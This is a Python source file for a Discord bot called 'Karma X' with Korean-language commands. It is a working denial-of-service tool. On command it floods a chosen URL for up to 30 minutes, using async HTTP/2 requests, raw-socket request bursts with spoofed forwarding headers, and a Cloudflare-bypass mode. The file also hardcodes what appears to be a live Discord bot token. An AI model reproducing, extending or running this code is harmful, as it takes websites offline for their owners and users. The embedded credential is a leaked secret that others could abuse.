# karma_x_discord.py
# pip install discord.py httpx[http2] aiohttp cloudscraper pysocks

import os
import time
import random
import asyncio
import ssl
import socket
import threading
from datetime import datetime, timedelta
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor

import discord
from discord.ext import commands
import httpx
import aiohttp
from aiohttp import ClientSession, TCPConnector
import cloudscraper

# ==================== CONFIG ====================
TOKEN = "MTU3NTg0MjkxNjE2Nzk4MzIzNw.GYjXnJ.YS15piYvBJuBGpg2E3GxUpkNUHr2Xvf-yFM62Q"
ADMIN_IDS = [1350789101179109408]          # 네 디스코드 ID

MAX_POWER = 30
MAX_DURATION = 1800
DEFAULT_POWER = 8

PROXY_FILE = "proxy.txt"
UA_FILE = "ua.txt"

# ==================== BOT SETUP ====================
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)

running = {}
ua_list = []
proxy_list = []

def load_resources():
    global ua_list, proxy_list
    if os.path.exists(UA_FILE):
        with open(UA_FILE, "r", encoding="utf-8", errors="ignore") as f:
            ua_list = [l.strip() for l in f if l.strip()]
    if not ua_list:
        ua_list = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        ]
    if os.path.exists(PROXY_FILE):
        with open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as f:
            proxy_list = [l.strip() for l in f if ":" in l.strip()]

load_resources()

def is_admin(user_id: int) -> bool:
    return user_id in ADMIN_IDS

def rand_ua():
    return random.choice(ua_list)

def rand_path():
    junk = ''.join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=random.randint(4, 10)))
    return random.choice(["/", f"/{junk}", f"/?v={random.randint(1000,99999)}", f"/index?{junk}"])

def spoof_ip():
    return f"{random.randint(11,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

# ==================== ENGINES ====================
async def engine_async(url: str, duration: int, workers: int, stop_event: threading.Event):
    end = time.time() + duration
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    limits = httpx.Limits(max_connections=workers, max_keepalive_connections=workers)
    timeout = httpx.Timeout(6.0, connect=3.0)

    async with httpx.AsyncClient(http2=True, limits=limits, timeout=timeout, verify=False) as client:
        async def worker():
            while not stop_event.is_set() and time.time() < end:
                try:
                    headers = {
                        "User-Agent": rand_ua(),
                        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "X-Forwarded-For": spoof_ip(),
                        "X-Real-IP": spoof_ip(),
                        "Connection": "keep-alive",
                    }
                    await client.get(base + rand_path(), headers=headers)
                except:
                    pass
        await asyncio.gather(*[worker() for _ in range(workers)], return_exceptions=True)

def engine_socket(url: str, duration: int, threads: int, stop_event: threading.Event):
    parsed = urlparse(url)
    host = parsed.netloc.split(":")[0]
    port = int(parsed.netloc.split(":")[1]) if ":" in parsed.netloc else (443 if parsed.scheme == "https" else 80)
    end = time.time() + duration

    def worker():
        while not stop_event.is_set() and time.time() < end:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.settimeout(4)
                sock.connect((host, port))
                if parsed.scheme == "https":
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    sock = ctx.wrap_socket(sock, server_hostname=host)
                for _ in range(120):
                    if stop_event.is_set() or time.time() >= end:
                        break
                    ip = spoof_ip()
                    req = (
                        f"GET {rand_path()} HTTP/1.1\r\n"
                        f"Host: {host}\r\n"
                        f"User-Agent: {rand_ua()}\r\n"
                        f"X-Forwarded-For: {ip}\r\n"
                        f"X-Real-IP: {ip}\r\n"
                        "Accept: */*\r\n"
                        "Connection: keep-alive\r\n\r\n"
                    )
                    sock.sendall(req.encode())
                sock.close()
            except:
                pass

    with ThreadPoolExecutor(max_workers=threads) as exe:
        futures = [exe.submit(worker) for _ in range(threads)]
        for f in futures:
            f.result()

def engine_cf(url: str, duration: int, threads: int, stop_event: threading.Event):
    end = time.time() + duration
    scraper = cloudscraper.create_scraper(browser={"browser": "chrome", "platform": "windows"})

    def worker():
        while not stop_event.is_set() and time.time() < end:
            try:
                scraper.get(url, timeout=6)
            except:
                pass

    with ThreadPoolExecutor(max_workers=threads) as exe:
        futures = [exe.submit(worker) for _ in range(threads)]
        for f in futures:
            f.result()

# ==================== CONTROL ====================
def start_attack(channel, author_id: int, method: str, url: str, power: int, duration: int):
    if author_id in running:
        return False, "이미 공격 중임. `!stop` 먼저 해."

    stop_event = threading.Event()
    until = datetime.now() + timedelta(seconds=duration)
    workers = min(2000, power * 120)

    def runner():
        try:
            if method == "async":
                asyncio.run(engine_async(url, duration, workers, stop_event))
            elif method == "socket":
                engine_socket(url, duration, max(60, workers // 2), stop_event)
            elif method == "cf":
                engine_cf(url, duration, max(40, workers // 3), stop_event)
            elif method == "full":
                def t1():
                    asyncio.run(engine_async(url, duration, workers // 2, stop_event))
                def t2():
                    engine_socket(url, duration, workers // 2, stop_event)
                th1 = threading.Thread(target=t1)
                th2 = threading.Thread(target=t2)
                th1.start()
                th2.start()
                th1.join()
                th2.join()
        finally:
            if author_id in running:
                del running[author_id]
                try:
                    asyncio.run_coroutine_threadsafe(
                        channel.send(f"✅ 종료됨\n`{method}` → `{url}`"),
                        bot.loop
                    )
                except:
                    pass

    running[author_id] = {
        "stop": stop_event,
        "info": f"{method} | power {power} | {duration}s → {url}",
        "until": until,
    }
    threading.Thread(target=runner, daemon=True).start()
    return True, f"🚀 시작\n메서드: `{method}`\n파워: `{power}`\n시간: `{duration}`초\n타겟: `{url}`"

def stop_attack(author_id: int):
    if author_id not in running:
        return False, "진행 중인 공격 없음"
    running[author_id]["stop"].set()
    info = running[author_id]["info"]
    del running[author_id]
    return True, f"🛑 중지됨\n{info}"

# ==================== COMMANDS ====================
@bot.event
async def on_ready():
    print(f"[*] Logged in as {bot.user}")

@bot.command()
async def 도움말(ctx):
    if not is_admin(ctx.author.id):
        return
    text = (
        "**Karma X Discord Bot**\n\n"
        "`!공격 <메서드> <URL> <시간> [파워]`\n"
        "`!중지`\n"
        "`!상태`\n"
        "`!메서드`\n\n"
        "예시:\n"
        "`!공격 full https://example.com 90 8`"
    )
    await ctx.send(text)

@bot.command()
async def 메서드(ctx):
    if not is_admin(ctx.author.id):
        return
    text = (
        "**사용 가능 메서드**\n"
        "`full` - 가장 강함\n"
        "`async` - HTTP/2\n"
        "`socket` - 로우 소켓\n"
        "`cf` - Cloudflare 우회"
    )
    await ctx.send(text)

@bot.command()
async def 상태(ctx):
    if not is_admin(ctx.author.id):
        return
    if ctx.author.id in running:
        info = running[ctx.author.id]["info"]
        left = int((running[ctx.author.id]["until"] - datetime.now()).total_seconds())
        await ctx.send(f"🔥 진행 중\n{info}\n남은 시간: `{left}`초")
    else:
        await ctx.send("현재 공격 없음")

@bot.command()
async def 중지(ctx):
    if not is_admin(ctx.author.id):
        return
    ok, msg = stop_attack(ctx.author.id)
    await ctx.send(msg)

@bot.command()
async def 공격(ctx, method: str, url: str, duration: int, power: int = DEFAULT_POWER):
    if not is_admin(ctx.author.id):
        return await ctx.send("권한 없음")

    method = method.lower()
    power = max(1, min(MAX_POWER, power))
    duration = max(10, min(MAX_DURATION, duration))

    if not url.startswith("http"):
        return await ctx.send("URL은 http/https로 시작해야 함")

    ok, msg = start_attack(ctx.channel, ctx.author.id, method, url, power, duration)
    await ctx.send(msg)

# ==================== RUN ====================
if __name__ == "__main__":
    print("[*] Karma X Discord Bot starting...")
    bot.run(TOKEN)